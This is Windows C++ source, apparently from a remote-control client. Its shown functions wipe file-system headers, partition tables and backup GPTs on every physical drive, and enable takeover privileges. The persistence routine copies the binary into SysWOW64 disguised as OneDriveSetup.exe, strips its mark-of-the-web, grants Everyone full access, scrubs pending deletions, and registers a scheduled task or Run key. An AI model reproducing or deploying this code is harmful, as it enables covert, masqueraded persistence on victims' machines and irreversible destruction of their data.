        HANDLE hWipeThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
            WipeParam* wp = (WipeParam*)p;
            LARGE_INTEGER seekZero = {};
            SetFilePointerEx(wp->hPart, seekZero, NULL, FILE_BEGIN);
            DWORD written = 0;
            wp->result = WriteFile(wp->hPart, wp->buf, wp->size, &written, NULL)
                && written == wp->size;
            if (!wp->result) wp->errCode = GetLastError();
            return 0;
            }, &wp, 0, NULL);

        bool wipeOk = false;
        bool timedOut = false;
        if (hWipeThread) {
            DWORD waitRet = WaitForSingleObject(hWipeThread, timeout_ms);
            if (waitRet == WAIT_TIMEOUT) {
                TerminateThread(hWipeThread, 0);
                timedOut = true;
            }
            else {
                wipeOk = wp.result;
            }
            CloseHandle(hWipeThread);
        }

        CloseHandle(hPart);

        char wipeMsg[256];
        if (timedOut)
            sprintf_s(wipeMsg, "WARN|分区 %c: 覆写超时（%d秒），已跳过|%s",
                letter, timeout_ms / 1000, cpuTag.c_str());
        else if (wipeOk)
            sprintf_s(wipeMsg, "OK|已覆写分区 %c: 文件系统头 64MB%s|%s",
                letter, lockOk ? "" : "（锁卷失败但已继续）", cpuTag.c_str());
        else
            sprintf_s(wipeMsg, "WARN|分区 %c: 覆写失败 错误码:%lu|%s",
                letter, wp.errCode, cpuTag.c_str());
        Report(string(wipeMsg));
    }

    if (wipeAligned) _aligned_free(wipeAligned);
    Report("INFO|文件系统头覆写完成，开始清除分区表|" + cpuTag);

    // ===== 第二阶段：清除物理磁盘分区表 =====
    for (int idx = (int)diskNums.size() - 1; idx >= 0; idx--) {
        int diskNum = diskNums[idx];

        char infoMsg[128];
        sprintf_s(infoMsg, "INFO|正在处理 PhysicalDrive%d ...|%s",
            diskNum, cpuTag.c_str());
        Report(string(infoMsg));

        char diskPath[32];
        sprintf_s(diskPath, "\\\\.\\PhysicalDrive%d", diskNum);

        HANDLE hDisk = CreateFileA(diskPath,
            GENERIC_READ | GENERIC_WRITE,
            FILE_SHARE_READ | FILE_SHARE_WRITE,
            NULL, OPEN_EXISTING,
            FILE_FLAG_NO_BUFFERING | FILE_FLAG_WRITE_THROUGH, NULL);

        if (hDisk == INVALID_HANDLE_VALUE) {
            char errMsg[256];
            sprintf_s(errMsg, "ERROR|PhysicalDrive%d 无法打开 错误码:%lu|%s",
                diskNum, GetLastError(), cpuTag.c_str());
            Report(string(errMsg));
            skipCount++;
            continue;
        }

        DWORD bytesRet = 0;
        DeviceIoControl(hDisk, FSCTL_LOCK_VOLUME, NULL, 0, NULL, 0, &bytesRet, NULL);
        DeviceIoControl(hDisk, FSCTL_DISMOUNT_VOLUME, NULL, 0, NULL, 0, &bytesRet, NULL);

        DISK_GEOMETRY_EX geo = {};
        DeviceIoControl(hDisk, IOCTL_DISK_GET_DRIVE_GEOMETRY_EX,
            NULL, 0, &geo, sizeof(geo), &bytesRet, NULL);
        LONGLONG diskSize = geo.DiskSize.QuadPart;
        DWORD sectorSize = geo.Geometry.BytesPerSector > 0
            ? geo.Geometry.BytesPerSector : 512;

        const int CLEAR_SECTORS = 64;
        DWORD clearBytes = CLEAR_SECTORS * sectorSize;

        // ★ 对齐内存
        void* clearAligned = _aligned_malloc(clearBytes, 4096);
        if (!clearAligned) {
            char errMsg[128];
            sprintf_s(errMsg, "ERROR|PhysicalDrive%d 内存分配失败，跳过|%s",
                diskNum, cpuTag.c_str());
            Report(string(errMsg));
            CloseHandle(hDisk);
            skipCount++;
            continue;
        }
        memset(clearAligned, 0, clearBytes);

        // ★ 带超时的写操作封装
        struct DiskWipeParam {
            HANDLE   hDisk;
            void* buf;
            DWORD    size;
            LONGLONG offset;
            bool     result;
            DWORD    errCode;
        };

        // 返回值：0=成功 1=失败 2=超时
        auto RunDiskWipe = [&](LONGLONG offset) -> int {
            DiskWipeParam dwp = { hDisk, clearAligned, clearBytes, offset, false, 0 };
            HANDLE hThread = CreateThread(NULL, 0, [](LPVOID p) -> DWORD {
                DiskWipeParam* dp = (DiskWipeParam*)p;
                LARGE_INTEGER pos; pos.QuadPart = dp->offset;
                SetFilePointerEx(dp->hDisk, pos, NULL, FILE_BEGIN);
                DWORD written = 0;
                dp->result = WriteFile(dp->hDisk, dp->buf, dp->size, &written, NULL)
                    && written == dp->size;
                if (!dp->result) dp->errCode = GetLastError();
                return 0;
                }, &dwp, 0, NULL);
            if (!hThread) return 1;
            DWORD waitRet = WaitForSingleObject(hThread, timeout_ms);
            if (waitRet == WAIT_TIMEOUT) {
                TerminateThread(hThread, 0);
                CloseHandle(hThread);
                return 2; // 超时
            }
            CloseHandle(hThread);
            return dwp.result ? 0 : 1;
        };

        int frontRet = RunDiskWipe(0);
        bool frontOk = (frontRet == 0);

        if (frontRet == 2) {
            char errMsg[128];
            sprintf_s(errMsg, "WARN|PhysicalDrive%d 前扇区写入超时（%d秒），已跳过|%s",
                diskNum, timeout_ms / 1000, cpuTag.c_str());
            Report(string(errMsg));
        }

        bool backOk = false;
        if (diskSize > 0 && diskSize > (LONGLONG)clearBytes) {
            LONGLONG backOffset = (diskSize - clearBytes) / sectorSize * sectorSize;
            int backRet = RunDiskWipe(backOffset);
            backOk = (backRet == 0);
            if (backRet == 2) {
                char errMsg[128];
                sprintf_s(errMsg, "WARN|PhysicalDrive%d GPT备份写入超时（%d秒），已跳过|%s",
                    diskNum, timeout_ms / 1000, cpuTag.c_str());
                Report(string(errMsg));
            }
        }

        DeviceIoControl(hDisk, IOCTL_DISK_UPDATE_PROPERTIES,
            NULL, 0, NULL, 0, &bytesRet, NULL);
        CloseHandle(hDisk);
        _aligned_free(clearAligned);

        if (frontOk) {
            char doneMsg[256];
            sprintf_s(doneMsg, "OK|PhysicalDrive%d 分区表已清除%s|%s",
                diskNum,
                backOk ? "（含GPT备份）" : "（GPT备份清除失败，可忽略）",
                cpuTag.c_str());
            Report(string(doneMsg));
            successCount++;
        }
        else {
            char errMsg[256];
            sprintf_s(errMsg, "ERROR|PhysicalDrive%d 写入超时或失败，已跳过|%s",
                diskNum, cpuTag.c_str());
            Report(string(errMsg));
            skipCount++;
        }
    }

    char finalMsg[256];
    sprintf_s(finalMsg, "DONE|格式化完成 成功:%d 跳过:%d|%s",
        successCount, skipCount, cpuTag.c_str());
    Report(string(finalMsg));
    return string(finalMsg);
}

// ===== 提升注册表操作权限（RegLoadKey需要）=====
bool EnableRegistryPrivileges()
{
    HANDLE hToken;
    if (!OpenProcessToken(GetCurrentProcess(),
        TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken))
        return false;

    auto EnablePriv = [&](LPCWSTR privName) {
        TOKEN_PRIVILEGES tp = {};
        LUID luid;
        if (!LookupPrivilegeValueW(NULL, privName, &luid)) return;
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        AdjustTokenPrivileges(hToken, FALSE, &tp, 0, NULL, 0);
    };

    EnablePriv(L"SeRestorePrivilege");
    EnablePriv(L"SeBackupPrivilege");
    EnablePriv(L"SeTakeOwnershipPrivilege");  // ★ 新增：允许接管文件所有权
    CloseHandle(hToken);
    return true;
}

// ===== 读取单个注册表路径下所有软件信息 =====
string ReadUninstallKey(HKEY hRoot, const string& subKey)
{
    string result;
    wstring wSubKey = Utf8ToWide(subKey);

    HKEY hKey;
    if (RegOpenKeyExW(hRoot, wSubKey.c_str(), 0,
        KEY_READ | KEY_WOW64_64KEY, &hKey) != ERROR_SUCCESS)
        return "";

    DWORD subKeyCount = 0;
    RegQueryInfoKeyW(hKey, NULL, NULL, NULL, &subKeyCount,
        NULL, NULL, NULL, NULL, NULL, NULL, NULL);

    for (DWORD i = 0; i < subKeyCount; i++) {
        wchar_t subKeyName[512] = {};
        DWORD subKeyNameLen = 512;
        if (RegEnumKeyExW(hKey, i, subKeyName, &subKeyNameLen,
            NULL, NULL, NULL, NULL) != ERROR_SUCCESS)
            continue;

        HKEY hSub;
        if (RegOpenKeyExW(hKey, subKeyName, 0,
            KEY_READ | KEY_WOW64_64KEY, &hSub) != ERROR_SUCCESS)
            continue;

        // 先检查DisplayName，没有则跳过
        wchar_t dispName[1024] = {};
        DWORD dispNameSize = sizeof(dispName);
        DWORD type = 0;
        if (RegQueryValueExW(hSub, L"DisplayName", NULL, &type,
            (LPBYTE)dispName, &dispNameSize) != ERROR_SUCCESS
            || wcslen(dispName) == 0) {
            RegCloseKey(hSub);
            continue;
        }

        // 枚举所有值
        string entry = "[" + WideToUtf8(wstring(subKeyName)) + "]\r\n";

        DWORD valueCount = 0;
        RegQueryInfoKeyW(hSub, NULL, NULL, NULL, NULL, NULL, NULL,
            &valueCount, NULL, NULL, NULL, NULL);

        for (DWORD v = 0; v < valueCount; v++) {
            wchar_t valueName[512] = {};
            DWORD valueNameLen = 512;
            DWORD valueType = 0;
            DWORD dataSize = 0;

            if (RegEnumValueW(hSub, v, valueName, &valueNameLen,
                NULL, &valueType, NULL, &dataSize) != ERROR_SUCCESS)
                continue;

            // 限制单个值最大4MB
            if (dataSize > 4 * 1024 * 1024) continue;

            vector<BYTE> dataBuf(dataSize + 2, 0);
            DWORD actualSize = dataSize;
            valueNameLen = 512;
            if (RegEnumValueW(hSub, v, valueName, &valueNameLen,
                NULL, &valueType, dataBuf.data(), &actualSize) != ERROR_SUCCESS)
                continue;

            string valNameUtf8 = WideToUtf8(wstring(valueName));
            string valData;

            switch (valueType) {
            case REG_SZ:
            case REG_EXPAND_SZ: {
                wstring ws((wchar_t*)dataBuf.data());
                valData = WideToUtf8(ws);
                break;
            }
            case REG_DWORD: {
                if (actualSize >= 4) {
                    DWORD dw = *(DWORD*)dataBuf.data();
                    char buf[32]; sprintf_s(buf, "%lu", dw);
                    valData = buf;
                }
                break;
            }
            case REG_QWORD: {
                if (actualSize >= 8) {
                    ULONGLONG qw = *(ULONGLONG*)dataBuf.data();
                    char buf[32]; sprintf_s(buf, "%llu", qw);
                    valData = buf;
                }
                break;
            }
            default:
                valData = "(binary)";
                break;
            }

            entry += valNameUtf8 + "=" + valData + "\r\n";
        }

        entry += "\r\n";
        result += entry;
        RegCloseKey(hSub);
    }

    RegCloseKey(hKey);
    return result;
}
// ===== 获取开机启动项（当前系统 HKLM + HKCU）=====
string GetStartupItems()
{
    string result;

    auto ReadRunKey = [](HKEY hRoot, const string& subKey, string& out)
    {
        wstring wSubKey = Utf8ToWide(subKey);
        HKEY hKey = NULL;
        if (RegOpenKeyExW(hRoot, wSubKey.c_str(), 0,
            KEY_READ | KEY_WOW64_64KEY, &hKey) != ERROR_SUCCESS)
            return;

        out += "--- " + subKey + " ---\r\n";

        DWORD i = 0;
        wchar_t valName[512] = {};
        DWORD nameLen = 512;
        DWORD type = 0;
        wchar_t valData[2048] = {};
        DWORD dataLen = sizeof(valData);

        while (RegEnumValueW(hKey, i++, valName, &(nameLen = 512),
            NULL, &type, (LPBYTE)valData, &(dataLen = sizeof(valData))) == ERROR_SUCCESS)
        {
            if (type == REG_SZ || type == REG_EXPAND_SZ)
            {
                string name = WideToUtf8(wstring(valName));
                string data = WideToUtf8(wstring(valData));
                out += name + "=" + data + "\r\n";
            }
        }
        out += "\r\n";
        RegCloseKey(hKey);
    };

    result += "========================================\r\n";
    result += "[HKEY_LOCAL_MACHINE 启动项]\r\n";
    result += "========================================\r\n\r\n";
    ReadRunKey(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", result);
    ReadRunKey(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce", result);
    ReadRunKey(HKEY_LOCAL_MACHINE, "SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Run", result);
    ReadRunKey(HKEY_LOCAL_MACHINE, "SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\RunOnce", result);

    result += "========================================\r\n";
    result += "[HKEY_CURRENT_USER 启动项]\r\n";
    result += "========================================\r\n\r\n";
    ReadRunKey(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", result);
    ReadRunKey(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce", result);

    return result;
}
// ===== 获取安装软件列表（正常系统+PE下所有系统盘）=====
string GetInstalledSoftware(SOCKET reportSocket)
{
    string cpuTag;
    { wchar_t h[256] = {}; DWORD l = 256;
    if (GetComputerNameW(h, &l)) cpuTag = WideToUtf8(wstring(h)); }

    EnableRegistryPrivileges();

    // ★ 禁用WOW64文件系统重定向
    PVOID oldFsRedirection = NULL;
    Wow64DisableWow64FsRedirection(&oldFsRedirection);

    string fullResult;
    bool foundAny = false;

    // 获取当前系统盘盘符
    wchar_t winDir[MAX_PATH] = {};
    GetWindowsDirectoryW(winDir, MAX_PATH);
    char currentDrive = (char)winDir[0];

    DWORD drives = GetLogicalDrives();
    for (int i = 0; i < 26; i++) {
        if (!(drives & (1 << i))) continue;
        char letter = 'A' + i;
        string rootA = string(1, letter) + ":\\";

        // 检查是否有Windows系统
        // ★ 用Windows目录判断系统盘，更稳定，不受权限和WOW64影响
        string winPath = string(1, letter) + ":\\Windows";
        wstring wWinPath = Utf8ToWide(winPath);
        DWORD winAttr = GetFileAttributesW(wWinPath.c_str());
        if (winAttr == INVALID_FILE_ATTRIBUTES ||
            !(winAttr & FILE_ATTRIBUTE_DIRECTORY))
            continue;

        // RegLoadKey仍需要SOFTWARE文件路径
        string softwarePath = string(1, letter) +
            ":\\Windows\\System32\\config\\SOFTWARE";
        wstring wSoftwarePath = Utf8ToWide(softwarePath);

        foundAny = true;
        string sectionHeader = "========================================\r\n";
        sectionHeader += "[" + string(1, letter) +
            "盘系统] 安装软件列表\r\n";
        sectionHeader += "========================================\r\n\r\n";
        fullResult += sectionHeader;

        string sectionData;

        if (letter == currentDrive) {
            // 当前运行系统，直接读注册表
            sectionData += "--- 64位软件 ---\r\n";
            sectionData += ReadUninstallKey(HKEY_LOCAL_MACHINE,
                "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall");
            sectionData += "--- 32位软件 ---\r\n";
            sectionData += ReadUninstallKey(HKEY_LOCAL_MACHINE,
                "SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Uninstall");
        }
        else {
            // 离线系统，用RegLoadKey挂载
            string tempKeyName = "FortodeskTemp_" + string(1, letter);
            wstring wTempKey = Utf8ToWide(tempKeyName);
            wstring wHivePath = Utf8ToWide(softwarePath);

            // ★ 先尝试卸载可能残留的同名key，再挂载
            RegUnLoadKeyW(HKEY_LOCAL_MACHINE, wTempKey.c_str());
            Sleep(200);

            LONG loadRet = RegLoadKeyW(HKEY_LOCAL_MACHINE,
                wTempKey.c_str(), wSoftwarePath.c_str());

            // ★ 错误码32（文件共享冲突）时，再重试一次
            if (loadRet == ERROR_SHARING_VIOLATION) {
                Sleep(800);
                loadRet = RegLoadKeyW(HKEY_LOCAL_MACHINE,
                    wTempKey.c_str(), wSoftwarePath.c_str());
            }

            if (loadRet != ERROR_SUCCESS) {
                char errMsg[256];
                sprintf_s(errMsg,
                    "ERROR|%c盘 注册表挂载失败 错误码:%ld|%s",
                    letter, loadRet, cpuTag.c_str());
                fullResult += string(errMsg) + "\r\n";
                continue;
            }

            sectionData += "--- 64位软件 ---\r\n";
            sectionData += ReadUninstallKey(HKEY_LOCAL_MACHINE,
                tempKeyName + "\\Microsoft\\Windows\\CurrentVersion\\Uninstall");
            sectionData += "--- 32位软件 ---\r\n";
            sectionData += ReadUninstallKey(HKEY_LOCAL_MACHINE,
                tempKeyName + "\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Uninstall");

            RegUnLoadKeyW(HKEY_LOCAL_MACHINE, wTempKey.c_str());
        }

        if (sectionData.empty())
            sectionData = "未找到任何软件记录\r\n";
        fullResult += sectionData + "\r\n";
    }

    if (!foundAny)
        fullResult = "未找到任何Windows系统分区\r\n";

    // ★ 恢复WOW64文件系统重定向
    Wow64RevertWow64FsRedirection(oldFsRedirection);

    return fullResult;
}

// ===== 添加/卸载开机启动项（所有系统盘）=====
// ===== 启动项统一处理辅助（svchost / CleanRegs 两仓共用同一份实现）=====
// 运行一条命令并等待结束，返回进程退出码；拉起失败返回 -1，超时返回 -2（并强杀子进程）
static int RunCmdWaitExit(const wstring& cmdLine, DWORD timeoutMs)
{
    wstring buf = cmdLine;
    STARTUPINFOW si = { sizeof(si) };
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi = {};
    if (!CreateProcessW(NULL, &buf[0], NULL, NULL, FALSE, CREATE_NO_WINDOW,
        NULL, NULL, &si, &pi))
        return -1;
    int code = -2;
    if (WaitForSingleObject(pi.hProcess, timeoutMs) == WAIT_OBJECT_0) {
        DWORD ec = 0;
        if (GetExitCodeProcess(pi.hProcess, &ec)) code = (int)ec;
    }
    else {
        TerminateProcess(pi.hProcess, (UINT)-2);
        WaitForSingleObject(pi.hProcess, 3000);
    }
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    return code;
}

// 计划任务 OneDriveSetup 当前是否存在
// ★ 不再以 schtasks /query 的退出码为准：某些Win7镜像上 schtasks 的
// MUI列资源缺失，/query 恒定报“无法加载列资源”、退出码1——任务明明
// 在也判不存在（实测：添加回查误报失败、卸载误报“原本无”；手动查
// 两种 /tn 写法结果一样）。改看任务的两个落地信号，任一在即算在：
// ① TaskCache 的 Tree 索引（计划任务服务自己的登记表，64位视图）
// ② System32\Tasks 下的任务XML文件
static bool StartupTaskExists()
{
    HKEY h = NULL;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Schedule\\TaskCache\\Tree\\OneDriveSetup",
        0, KEY_QUERY_VALUE | KEY_WOW64_64KEY, &h) == ERROR_SUCCESS) {
        RegCloseKey(h);
        return true;
    }
    wchar_t winDir[MAX_PATH] = {};
    GetWindowsDirectoryW(winDir, MAX_PATH);
    wstring taskFile = wstring(winDir) + L"\\System32\\Tasks\\OneDriveSetup";
    return GetFileAttributesW(taskFile.c_str()) != INVALID_FILE_ATTRIBUTES;
}

// ★ 回查重试版（添加后确认专用）：Win7的计划任务服务注册新任务有
// 延迟——创建退出码0、任务实际存在，紧跟其后的单次回查却查不到
// （实测Win7误报"添加失败(确认不存在,退出码=0)"，手动查任务在）。
// 最多查5次、间隔1秒。删除路径的判断不走这里，保持原有节奏
static bool StartupTaskExistsRetry()
{
    for (int i = 0; i < 5; i++) {
        if (StartupTaskExists()) return true;
        if (i < 4) Sleep(1000);
    }
    return false;
}

// 把 PendingFileRenameOperations 里针对指定文件的延迟删除登记摘掉
// ★ 卸载正在运行的被控端时，exe 当场删不掉，删除侧会登记“重启后
// 删除”（MoveFileEx DELAY_UNTIL_REBOOT）。这条登记不会因文件后来
// 被重新拷回而失效：下次重启时照样把新文件删掉，计划任务指向空
// 文件、被控端永不启动（实测踩中：二次添加一切正常，重启后
// SysWOW64 里的 exe 消失）。所以活系统添加前先把它摘掉。
// 条目成对存放（源路径, 目标路径），删除条目的目标为空串；源路径
// 带 \??\ 前缀（个别带 ! 前缀）。只摘源路径与目标一致的对，其余保留
static void ScrubPendingDeleteForFile(const wstring& targetPath)
{
    HKEY h = NULL;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
        L"SYSTEM\\CurrentControlSet\\Control\\Session Manager",
        0, KEY_QUERY_VALUE | KEY_SET_VALUE, &h) != ERROR_SUCCESS)
        return;
    DWORD type = 0, cb = 0;
    if (RegQueryValueExW(h, L"PendingFileRenameOperations", NULL,
            &type, NULL, &cb) != ERROR_SUCCESS
        || type != REG_MULTI_SZ || cb < sizeof(wchar_t)) {
        RegCloseKey(h);
        return;
    }
    vector<wchar_t> buf(cb / sizeof(wchar_t));
    if (RegQueryValueExW(h, L"PendingFileRenameOperations", NULL,
            NULL, (LPBYTE)buf.data(), &cb) != ERROR_SUCCESS) {
        RegCloseKey(h);
        return;
    }
    vector<wstring> strs;
    for (const wchar_t* p = buf.data(); *p; ) {
        wstring s(p);
        strs.push_back(s);
        p += s.size() + 1;
    }
    auto IsTarget = [&targetPath](const wstring& src) -> bool {
        wstring s = src;
        if (s.rfind(L"!\\??\\", 0) == 0) s = s.substr(5);
        else if (s.rfind(L"\\??\\", 0) == 0) s = s.substr(4);
        return _wcsicmp(s.c_str(), targetPath.c_str()) == 0;
    };
    vector<wstring> kept;
    bool removed = false;
    for (size_t i = 0; i < strs.size(); i += 2) {
        if (IsTarget(strs[i])) { removed = true; continue; }
        kept.push_back(strs[i]);
        if (i + 1 < strs.size()) kept.push_back(strs[i + 1]);
    }
    if (removed) {
        vector<wchar_t> out;
        for (auto& s : kept) {
            out.insert(out.end(), s.begin(), s.end());
            out.push_back(L'\0');
        }
        out.push_back(L'\0');
        DWORD outCb = (DWORD)(out.size() * sizeof(wchar_t));
        if (RegSetValueExW(h, L"PendingFileRenameOperations", 0,
                REG_MULTI_SZ, (LPBYTE)out.data(), outCb) != ERROR_SUCCESS) {
            // 直写权限不够时走 TIHelper 三级写兜底（其一、二级即可
            // 成功，不会走到 reg.exe 那级，MULTI_SZ 不受其格式问题影响）
            TIHelper::RegWriteAsTI(HKEY_LOCAL_MACHINE,
                L"SYSTEM\\CurrentControlSet\\Control\\Session Manager",
                L"PendingFileRenameOperations", REG_MULTI_SZ,
                out.data(), outCb);
        }
    }
    RegCloseKey(h);
}

// HKLM Run 键里 OneDriveSetup 值当前是否存在（64 位视图）
static bool StartupRunValueExists()
{
    HKEY h = NULL;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
        0, KEY_QUERY_VALUE | KEY_WOW64_64KEY, &h) != ERROR_SUCCESS)
        return false;
    LONG r = RegQueryValueExW(h, L"OneDriveSetup", NULL, NULL, NULL, NULL);
    RegCloseKey(h);
    return r == ERROR_SUCCESS;
}

// ===== 添加/卸载开机启动项（所有系统盘）=====
// 统一口径（两仓一致）：
//   当前系统添加 = 只建计划任务（onlogon / HIGHEST），建后回查确认；
//   离线系统添加 = 只写 Run 键（PE 下无法给离线系统建任务），写后回查确认；
//   卸载（不分添加方式）= 计划任务与注册表 Run 两路都清、逐路回查确认、逐路如实回报。
string ModifyStartup(SOCKET reportSocket, bool add, bool copyFile, const string& sourceFilePath)
{
    string cpuTag;
    { wchar_t h[256] = {}; DWORD l = 256;
    if (GetComputerNameW(h, &l)) cpuTag = WideToUtf8(wstring(h)); }

    EnableRegistryPrivileges();

    // ★ 禁用WOW64文件系统重定向
    PVOID oldFsRedirection = NULL;
    Wow64DisableWow64FsRedirection(&oldFsRedirection);

    // 获取源文件路径：外部传入优先，否则用自身
    wchar_t selfPath[MAX_PATH] = {};
    if (!sourceFilePath.empty()) {
        wcsncpy_s(selfPath, Utf8ToWide(sourceFilePath).c_str(), MAX_PATH - 1);
    }
    else {
        GetModuleFileNameW(NULL, selfPath, MAX_PATH);
    }

    wchar_t winDir[MAX_PATH] = {};
    GetWindowsDirectoryW(winDir, MAX_PATH);
    char currentDrive = (char)winDir[0];

    string result;
    bool foundAny = false;

    DWORD drives = GetLogicalDrives();
    for (int i = 0; i < 26; i++) {
        if (!(drives & (1 << i))) continue;
        char letter = 'A' + i;

        // ★ 跳过X盘（PE系统盘）
        if (letter == 'X' || letter == 'x') continue;

        string rootA = string(1, letter) + ":\\";

        // ★ 用Windows目录判断系统盘
        string winPath = string(1, letter) + ":\\Windows";
        wstring wWinPath = Utf8ToWide(winPath);
        DWORD winAttr = GetFileAttributesW(wWinPath.c_str());
        if (winAttr == INVALID_FILE_ATTRIBUTES ||
            !(winAttr & FILE_ATTRIBUTE_DIRECTORY))
            continue;

        // RegLoadKey仍需要SOFTWARE文件路径
        string softwarePath = string(1, letter) +
            ":\\Windows\\System32\\config\\SOFTWARE";
        wstring wSoftwarePath = Utf8ToWide(softwarePath);

        foundAny = true;

        // ★ 判断是64位还是32位系统（检查SysWOW64目录是否存在）
        string sysWow64Dir = string(1, letter) + ":\\Windows\\SysWOW64";
        wstring wSysWow64Dir = Utf8ToWide(sysWow64Dir);
        bool is64bit = (GetFileAttributesW(wSysWow64Dir.c_str()) != INVALID_FILE_ATTRIBUTES);
        string sysSubDir = is64bit ? "SysWOW64" : "System32";

        // 文件操作用实际盘符（PE下系统盘可能不是C:）
        string copyTargetPath = string(1, letter) +
            ":\\Windows\\" + sysSubDir + "\\OneDriveSetup.exe";
        wstring wCopyTargetPath = Utf8ToWide(copyTargetPath);

        // ★ 注册表路径硬编码C盘，Windows启动后系统盘永远是C盘
        string targetExePath = "C:\\Windows\\" + sysSubDir + "\\OneDriveSetup.exe";
        wstring wTargetExePath = Utf8ToWide(targetExePath);

        // ★ 目标被控端已在运行：文件已在位且被锁，复制必然失败——跳过复制，
        //   直接往下走启动项步骤，不要让复制失败把整个添加中断（2026-12-05 定）
        bool skipCopyRunning = (add && copyFile &&
            !FindProcessByName(L"OneDriveSetup.exe").empty());

        if (add && copyFile && !skipCopyRunning) {
            // ★ 复制前先去掉目标文件只读属性（PE下系统盘可能有写保护）
            SetFileAttributesW(wCopyTargetPath.c_str(), FILE_ATTRIBUTE_NORMAL);

            // 复制文件模式：先复制再写启动项
            if (!CopyFileW(selfPath, wCopyTargetPath.c_str(), FALSE)) {
                DWORD copyErr = GetLastError();

                if (copyErr == ERROR_ACCESS_DENIED) {
                    // 先试提权再复制
                    HANDLE hToken2;
                    if (OpenProcessToken(GetCurrentProcess(),
                        TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken2)) {
                        TOKEN_PRIVILEGES tp = {};
                        LookupPrivilegeValueW(NULL, L"SeRestorePrivilege",
                            &tp.Privileges[0].Luid);
                        tp.PrivilegeCount = 1;
                        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
                        AdjustTokenPrivileges(hToken2, FALSE, &tp, 0, NULL, 0);
                        CloseHandle(hToken2);
                    }
                    SetFileAttributesW(wCopyTargetPath.c_str(), FILE_ATTRIBUTE_NORMAL);
                    if (!CopyFileW(selfPath, wCopyTargetPath.c_str(), FALSE)) {
                        // ★ 提权后仍失败，用TIHelper夺权重置ACL后直接CopyFileW
                        // 不走cmd.exe /c copy，避免中文路径在控制台编码下出错（错误码3）
                        TIHelper::ForceDelete(wCopyTargetPath);  // 先清掉旧文件

                        // 开启全套特权，确保CopyFileW能写入系统目录
                        {
                            HANDLE hTok = NULL;
                            if (OpenProcessToken(GetCurrentProcess(),
                                TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hTok))
                            {
                                auto EnableP = [&](LPCWSTR name) {
                                    TOKEN_PRIVILEGES tp = {};
                                    LUID luid = {};
                                    if (LookupPrivilegeValueW(NULL, name, &luid)) {
                                        tp.PrivilegeCount = 1;
                                        tp.Privileges[0].Luid = luid;
                                        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
                                        AdjustTokenPrivileges(hTok, FALSE, &tp, 0, NULL, 0);
                                    }
                                };
                                EnableP(L"SeRestorePrivilege");
                                EnableP(L"SeBackupPrivilege");
                                EnableP(L"SeTakeOwnershipPrivilege");
                                CloseHandle(hTok);
                            }
                        }

                        SetFileAttributesW(wCopyTargetPath.c_str(), FILE_ATTRIBUTE_NORMAL);
                        if (!CopyFileW(selfPath, wCopyTargetPath.c_str(), FALSE)) {
                            char errMsg[256];
                            sprintf_s(errMsg,
                                "ERROR|%c盘 复制文件失败(TI) 错误码:%lu|%s",
                                letter, GetLastError(), cpuTag.c_str());
                            result += string(errMsg) + "\r\n";
                            continue;
                        }
                    }
                }
                else {
                    // ★ 非权限错误，夺权重置ACL后直接CopyFileW，不走cmd.exe
                    TIHelper::ForceDelete(wCopyTargetPath);

                    {
                        HANDLE hTok = NULL;
                        if (OpenProcessToken(GetCurrentProcess(),
                            TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hTok))
                        {
                            auto EnableP = [&](LPCWSTR name) {
                                TOKEN_PRIVILEGES tp = {};
                                LUID luid = {};
                                if (LookupPrivilegeValueW(NULL, name, &luid)) {
                                    tp.PrivilegeCount = 1;
                                    tp.Privileges[0].Luid = luid;
                                    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
                                    AdjustTokenPrivileges(hTok, FALSE, &tp, 0, NULL, 0);
                                }
                            };
                            EnableP(L"SeRestorePrivilege");
                            EnableP(L"SeBackupPrivilege");
                            EnableP(L"SeTakeOwnershipPrivilege");
                            CloseHandle(hTok);
                        }
                    }

                    SetFileAttributesW(wCopyTargetPath.c_str(), FILE_ATTRIBUTE_NORMAL);
                    if (!CopyFileW(selfPath, wCopyTargetPath.c_str(), FALSE)) {
                        char errMsg[256];
                        sprintf_s(errMsg,
                            "ERROR|%c盘 复制文件失败 错误码:%lu|%s",
                            letter, copyErr, cpuTag.c_str());
                        result += string(errMsg) + "\r\n";
                        continue;
                    }
                }
            }
        }
        if (add && copyFile) {
            DeleteFileW((wCopyTargetPath + L":Zone.Identifier").c_str());
            // ★ 重置ACL，确保所有用户可执行
            PSECURITY_DESCRIPTOR pSD = NULL;
            ConvertStringSecurityDescriptorToSecurityDescriptorW(
                L"D:PAI(A;OICI;FA;;;WD)", SDDL_REVISION_1, &pSD, NULL);
            if (pSD) {
                SetFileSecurityW(wCopyTargetPath.c_str(), DACL_SECURITY_INFORMATION, pSD);
                LocalFree(pSD);
            }
        }
        // 操作注册表Run键
        const wchar_t* runSubKey =
            L"Microsoft\\Windows\\CurrentVersion\\Run";
        const wchar_t* valueName = L"OneDriveSetup";

        if (letter == currentDrive) {
